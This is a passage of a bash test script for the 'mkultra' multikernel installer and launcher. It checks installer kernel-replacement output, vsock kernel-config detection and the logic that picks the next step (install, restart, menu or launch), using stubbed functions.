[ "$(grep -c 'was built without the connection' "${IN}/old.out")" -ge 2 ] && grep -q 'pinned: af74898a6646' "${IN}/old.out" && ! grep -q 'use the one that is installed' "${IN}/old.out" && ok "installer: replaces a kernel that cannot reach a child, by the tested version" || bad "installer: old kernel" "$(tail -40 "${IN}/old.out")"
grep -q 'Step 4 of 12: kerf' "${IN}/old.out" && grep -q 'One restart is left' "${IN}/old.out" && ok "installer: kerf, restart and test again for the new kernel" || bad "installer: after a new kernel" "$(tail -40 "${IN}/old.out")"
grep -q 'use the one that is installed (6.18.1-mkultra)' "${IN}/other.out" && ! grep -q 'Step 4 of 12: kerf' "${IN}/other.out" && grep -q 'One restart is left' "${IN}/other.out" && grep -q 'modules of the new kernel to the child' "${IN}/other.out" && ok "installer: the same when another installed kernel takes over, and a kept disk child gets its modules" || bad "installer: another kernel" "$(tail -60 "${IN}/other.out")"
ko() { ( eval "$(sed -n '/^kernel_origin_unknown()/,/^}/p; /^step_kernel()/,/^}/p' "${ROOT}/install")"; MK_STATE="${W}/ko"; mkdir -p "${MK_STATE}"; echo x > "${MK_STATE}/kernel-source.env"; MK_DRY_RUN=0 KERNEL_BUILT_COMMIT=c KERNEL_BUILT_DATE=d DET_MK_KERNEL=new HOST_KERNEL_VERSION="$1"
    for f in mk_detect_all mk_detect_load plan_kernel_version _ui_auto plan_kernel_use kernel_changes mark; do eval "${f}() { :; }"; done; plan_kernel_changes() { [ "${HOST_KERNEL_VERSION}" != new ]; }; set_conf() { printf -v "$1" '%s' "$2"; }
    step_kernel; echo "${HOST_KERNEL_VERSION}:${KERNEL_BUILT_COMMIT}${KERNEL_BUILT_DATE}:$(ls "${MK_STATE}")" ); }
eq "installer: another kernel does not get the kerf of the last build" "$(ko old) $(ko new)" "new:: new:cd:kernel-source.env"
kl() { ( _R="${W}/kl"; mkdir -p "${_R}/lib/modules/$1"; printf '%s\n' "${@:2}" > "${_R}/lib/modules/$1/config"; mk_kconfig_link "$1" && echo yes || echo no ); }
eq "kernel config: link built in, as modules, missing" "$(kl 1 CONFIG_VSOCKETS=y CONFIG_MULTIKERNEL_VSOCKETS=y) $(kl 2 CONFIG_VSOCKETS=m CONFIG_MULTIKERNEL_VSOCKETS=m) $(kl 3 '# CONFIG_VSOCKETS is not set')" "yes yes no"

echo "== sudo mkultra: the next step =="
sed -n '/^cmd_next() {/,/^}/p' "${ROOT}/bin/mkultra" > "${W}/next.sh"
nx() { # INSTALLED(yes|no|restart) ON-MK-KERNEL CHILD ANSWER
    ( MK_STATE="${W}/nx"; MK_RUN="${W}/nx"; rm -rf "${W}/nx"; mkdir -p "${W}/nx" "${W}/nxr"; MK_ROOT="${W}/nxr"; SELF=launcher; ON="$2"; CH="$3"; AN="$4"
      [ "$1" = yes ] && echo done=done > "${MK_STATE}/install.state"; [ "${CH}" = active ] && echo agent > "${MK_RUN}/active-instance"
      echo 'echo installer' > "${MK_ROOT}/install"; [ "$1" = no ] && echo "echo done=done > '${MK_STATE}/install.state'" >> "${MK_ROOT}/install"
      need_conf() { :; }; mk_load_config() { :; }; mk_detect_all() { :; }; mk_detect_load() { DET_RUNNING_IS_MK="${ON}"; }; mk_mount_sysfs() { :; }
      mk_restart_offer() { echo restart; }; mk_instance_status() { echo "${CH}"; }; cmd_tui() { echo menu; }; mk_child_devices() { :; }; mk_confirm() { [ "${AN}" = y ]; }
      launcher() { echo "$*"; }; . "${W}/next.sh"; cmd_next ) | grep -v '^$\|not running' | tr '\n' ' '
}
( mk_is_tty() { :; }; mk_confirm() { :; }; mk_boot_oneshot_host() { MK_ONESHOT=1; }; systemctl() { return 1; }; mk_restart_offer; echo "back $?" ) 2>&1 | grep -q 'back 1' && ok "a restart that fails is told" || bad "restart offer"
eq "next: not installed, installer first; it ends with a restart" "$(nx restart no '' y)" "installer "
eq "next: installed and tested, then the child starts"            "$(nx no yes '' y)" "installer launch --console "
eq "next: on the normal kernel, offer the restart"                "$(nx yes no '' y)" "restart "
eq "next: a child runs, show the menu"                            "$(nx yes yes active y)" "menu "
eq "next: ready, start the child"                                 "$(nx yes yes '' y)" "launch --console "
eq "next: ready but not now, show the menu"                       "$(nx yes yes '' n)" "menu "
grep -q 'Usage\|mkultra - PROJ-MK-ULTRA' <<< "$(bash "${ROOT}/bin/mkultra" </dev/null 2>&1)" && ok "next: without a terminal, only the help" || bad "next: help"

echo
echo "${pass} passed, ${fail} failed"
[ "${fail}" = 0 ]
